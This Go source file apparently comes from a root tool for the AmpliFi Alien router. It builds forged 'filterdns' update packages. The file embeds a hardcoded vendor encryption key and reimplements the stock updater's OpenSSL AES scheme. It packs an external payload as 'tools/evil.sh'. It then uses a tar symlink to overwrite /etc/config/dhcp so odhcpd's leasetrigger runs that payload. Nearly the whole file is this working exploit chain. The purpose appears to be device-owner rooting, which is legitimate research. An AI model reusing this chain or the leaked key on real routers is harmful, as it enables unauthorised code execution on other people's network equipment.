package main

// Builds the two filterdns update packages used by the AmpliFi Alien root
// method. Ported from alien_installer/vendor/alienroot/make_pkgs.py
// (DSGM-GMSD/amplifi-alien-root, MIT), with OpenSSL-compatible AES-256-CBC
// encryption implemented with the Go standard library.

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	_ "embed"
	"fmt"
	"time"
)

//go:embed alien_installer/vendor/alienroot/payload.sh
var payloadScript []byte

const defaultFilterKey = "QbBMhmDvVQ4ffV1INfGAXasZPk0pXNsvA375QTeEmTI4cWEpdtRyq0A8v6xcHGZgxN" +
	"HeRHQg4v3NcIGepaO0GqYvDXWSzm2vLRVfXbsDmga5rjYnlo0sp4UaGTOSM7vsd939J" +
	"txRwkLsnZ0K422KTMpfxQKAs9A10MTMjlIIVpgcXVOaTncRQX8kX4XEVHnQbeAuKyGf" +
	"zHgNKv0xES5EPNBNHF5Soddt4Qy9hUonzsuw4NYo2rrwmxTh9IwS2YNtewIv1o"

type tarEntry struct {
	name string
	data []byte
	mode int64
}

type tarSymlink struct {
	name   string
	target string
}

func tarInfoHeader(name string, size int64, mode int64, typ byte, linkname string) *tar.Header {
	return &tar.Header{
		Name:     name,
		Mode:     mode,
		Size:     size,
		Typeflag: typ,
		Linkname: linkname,
		ModTime:  time.Unix(0, 0),
		Format:   tar.FormatUSTAR,
	}
}

func makeTarGz(entries []tarEntry) ([]byte, error) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, e := range entries {
		if err := tw.WriteHeader(tarInfoHeader(e.name, int64(len(e.data)), e.mode, tar.TypeReg, "")); err != nil {
			return nil, err
		}
		if _, err := tw.Write(e.data); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	if err := gz.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

func makeTar(entries []tarEntry, symlinks []tarSymlink) ([]byte, error) {
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range entries {
		if err := tw.WriteHeader(tarInfoHeader(e.name, int64(len(e.data)), e.mode, tar.TypeReg, "")); err != nil {
			return nil, err
		}
		if _, err := tw.Write(e.data); err != nil {
			return nil, err
		}
	}
	for _, s := range symlinks {
		if err := tw.WriteHeader(tarInfoHeader(s.name, 0, 0o777, tar.TypeSymlink, s.target)); err != nil {
			return nil, err
		}
	}
	if err := tw.Close(); err != nil {
		return nil, err
	}
	return buf.Bytes(), nil
}

// encryptOpenSSL matches the stock updater and the reference make_pkgs.py:
//
//	openssl enc -aes-256-cbc -md sha256 -iter 6144 -salt -kfile key
//
// OpenSSL reads at most 127 characters from the key file (the stock 4.0.8
// binary and the host OpenSSL both do this; verified against the stock updater
// in the lab), strips the trailing newline, and uses PBKDF2-HMAC-SHA256 with
// 6144 iterations to derive the 32-byte key and 16-byte IV.
func encryptOpenSSL(plain []byte, key string) ([]byte, error) {
	salt := make([]byte, 8)
	if _, err := rand.Read(salt); err != nil {
		return nil, err
	}
	passphrase := key
	if len(passphrase) > 127 {
		passphrase = passphrase[:127]
	}
	dk := pbkdf2SHA256([]byte(passphrase), salt, 6144, 48)
	aesKey := dk[:32]
	iv := dk[32:48]
	block, err := aes.NewCipher(aesKey)
	if err != nil {
		return nil, err
	}
	padLen := aes.BlockSize - len(plain)%aes.BlockSize
	padded := make([]byte, 0, len(plain)+padLen)
	padded = append(padded, plain...)
	padded = append(padded, bytes.Repeat([]byte{byte(padLen)}, padLen)...)
	ciphertext := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ciphertext, padded)
	out := make([]byte, 0, 8+8+len(ciphertext))
	out = append(out, []byte("Salted__")...)
	out = append(out, salt...)
	out = append(out, ciphertext...)
	return out, nil
}

func buildRunA(payload []byte, version, key string) (plain, outer []byte, digest string, err error) {
	db, err := makeTarGz([]tarEntry{
		{"version", []byte(version + "\n"), 0o644},
		{"blacklists/ads", []byte("example.com\n"), 0o644},
		{"tools/evil.sh", payload, 0o755},
	})
	if err != nil {
		return nil, nil, "", err
	}
	digest = sha256Bytes(db)
	plain, err = makeTar([]tarEntry{
		{"db", db, 0o644},
		{"sha256sum", []byte(digest + "  db\n"), 0o644},
	}, nil)
	if err != nil {
		return nil, nil, "", err
	}
	enc, err := encryptOpenSSL(plain, key)
	if err != nil {
		return nil, nil, "", err
	}
	outer, err = makeTar([]tarEntry{{"package.enc", enc, 0o644}}, nil)
	if err != nil {
		return nil, nil, "", err
	}
	return plain, outer, digest, nil
}

func buildRunB(dhcpBase []byte, version, key string) (newDhcp, outer []byte, err error) {
	_ = version // kept for parity with the reference implementation
	marker := []byte("config odhcpd 'odhcpd'\n")
	if !bytes.Contains(dhcpBase, marker) {
		return nil, nil, fmt.Errorf("base dhcp config has no \"config odhcpd 'odhcpd'\" section")
	}
	idx := bytes.Index(dhcpBase, marker)
	insertAt := idx + len(marker)
	opt := []byte("\toption leasetrigger '/tmp/dns-filter-db/tools/evil.sh'\n")
	segEnd := len(dhcpBase)
	if rel := bytes.Index(dhcpBase[insertAt:], []byte("\nconfig ")); rel >= 0 {
		segEnd = insertAt + rel
	}
	segment := dhcpBase[insertAt:segEnd]
	if bytes.Contains(segment, []byte("leasetrigger")) {
		lines := bytes.Split(segment, []byte("\n"))
		for i := range lines {
			if bytes.Contains(lines[i], []byte("leasetrigger")) {
				lines[i] = []byte("\toption leasetrigger '/tmp/dns-filter-db/tools/evil.sh'")
			}
		}
		newDhcp = make([]byte, 0, len(dhcpBase)+32)
		newDhcp = append(newDhcp, dhcpBase[:insertAt]...)
		newDhcp = append(newDhcp, bytes.Join(lines, []byte("\n"))...)
		newDhcp = append(newDhcp, dhcpBase[segEnd:]...)
	} else {
		newDhcp = make([]byte, 0, len(dhcpBase)+len(opt))
		newDhcp = append(newDhcp, dhcpBase[:insertAt]...)
		newDhcp = append(newDhcp, opt...)
		newDhcp = append(newDhcp, dhcpBase[insertAt:]...)
	}
	if !bytes.HasSuffix(newDhcp, []byte("\n")) {
		newDhcp = append(newDhcp, '\n')
	}
	enc, err := encryptOpenSSL(newDhcp, key)
	if err != nil {
		return nil, nil, err
	}
	outer, err = makeTar(
		[]tarEntry{{"package.enc", enc, 0o644}},
		[]tarSymlink{{"package.plain", "/etc/config/dhcp"}},
	)
	if err != nil {
		return nil, nil, err
	}
	return newDhcp, outer, nil
}
